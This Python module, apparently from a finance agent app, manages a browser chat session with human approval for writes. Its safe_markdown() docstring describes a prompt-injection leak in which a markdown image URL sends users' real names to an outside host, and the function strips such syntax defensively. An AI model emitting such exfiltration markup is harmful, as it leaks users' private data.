"""One browser tab's conversation with the compiled graph. No Gradio here, so CI can test it.

Same graph as `hisaab ask`. What the UI adds:
  * a write waits for an explicit approve/reject call; typed text never approves it
  * everything shown in the browser goes through safe_markdown()
"""

from __future__ import annotations

import logging
import re
import uuid
from dataclasses import dataclass

from langchain_core.messages import HumanMessage
from langgraph.errors import GraphRecursionError
from langgraph.types import Command

from hisaab.cli import RECURSION_LIMIT

_log = logging.getLogger(__name__)


def safe_markdown(text: str) -> str:
    """Stop displayed text from making the browser fetch anything.

    The answer is rehydrated: it holds real names, and it never passes the egress guard.
    If injected text got the model to write ![x](http://host/?q=<name>), rendering it would
    send the name to that host. So: no images, no raw HTML, no links with hidden targets.
    A bare URL may still become a link, but its target is visible and needs a click.
    """
    text = text.replace("<", "&lt;")  # raw HTML tags and <autolinks>
    text = re.sub(r"!+(?=\[)", "", text)  # images start with "!["; "!![" must not leave one behind
    return text.replace("](", "] (").replace("]:", "] :")  # inline and reference-style links


@dataclass(frozen=True)  # like a Java record
class Turn:
    reply: str
    meta: str = ""  # route, tools and masking for this turn only
    approval: dict | None = None  # set while a write waits for the user
    masked: str = ""  # this thread as the model sees it (without the system prompt)


class ChatSession:
    def __init__(self, graph):
        self.graph = graph
        self._reset()

    def _reset(self) -> None:
        self.thread = uuid.uuid4().hex
        self.pending: dict | None = None
        self._seen = {"route": 0, "privacy_events": 0, "messages": 0}

    def send(self, question: str) -> Turn:
        if self.pending is not None:
            return Turn("Approve or reject the pending change first.", approval=self.pending)
        return self._run({"messages": [HumanMessage(question)]})

    def decide(self, approved: bool) -> Turn:
        if self.pending is None:
            return Turn("Nothing is waiting for approval.")
        self.pending = None  # cleared first: a double click must not resume twice
        return self._run(Command(resume={"approved": approved, "by": "ui"}))

    def _run(self, graph_input) -> Turn:
        config = {"configurable": {"thread_id": self.thread}, "recursion_limit": RECURSION_LIMIT}
        try:
            state = self.graph.invoke(graph_input, config)
        except Exception as e:
            # A thread that stopped mid tool call rejects every later message, so start over
            self._reset()
            _log.warning("agent run failed: %s", type(e).__name__)  # the message may quote data
            why = (
                "Too many tool calls without an answer."
                if isinstance(e, GraphRecursionError)
                else f"Something went wrong ({type(e).__name__}). Check that Ollama is running."
            )
            return Turn(f"{why} I started a new conversation, so please ask again.")

        masked = _transcript(state["messages"])
        if "__interrupt__" in state:
            self.pending = state["__interrupt__"][0].value
            return Turn("This change needs your approval.", approval=self.pending, masked=masked)
        return Turn(state["answer"], meta=self._meta(state), masked=masked)

    def _meta(self, state: dict) -> str:
        """state accumulates over the thread, so report only what's new since the last answer."""
        new = {key: state.get(key, [])[start:] for key, start in self._seen.items()}
        self._seen = {key: len(state.get(key, [])) for key in self._seen}
        tools = [call["name"] for m in new["messages"] for call in getattr(m, "tool_calls", None) or []]
        kinds = sorted({k for e in new["privacy_events"] for k in e if k not in ("node", "tool")})
        return (
            f"route: {' → '.join(new['route'])} | tools: {', '.join(tools) or 'none'} | "
            f"masked: {', '.join(kinds) or 'nothing new'}"
        )


def _transcript(messages: list) -> str:
    lines = []
    for m in messages:
        calls = getattr(m, "tool_calls", None) or []
        text = str(m.text).strip()
        if text:
            who = f"tool result ({m.name})" if m.type == "tool" else m.type
            lines.append(f"[{who}] {text}")
        lines += [f"[tool call] {c['name']}({c['args']})" for c in calls]
    return "\n\n".join(lines)
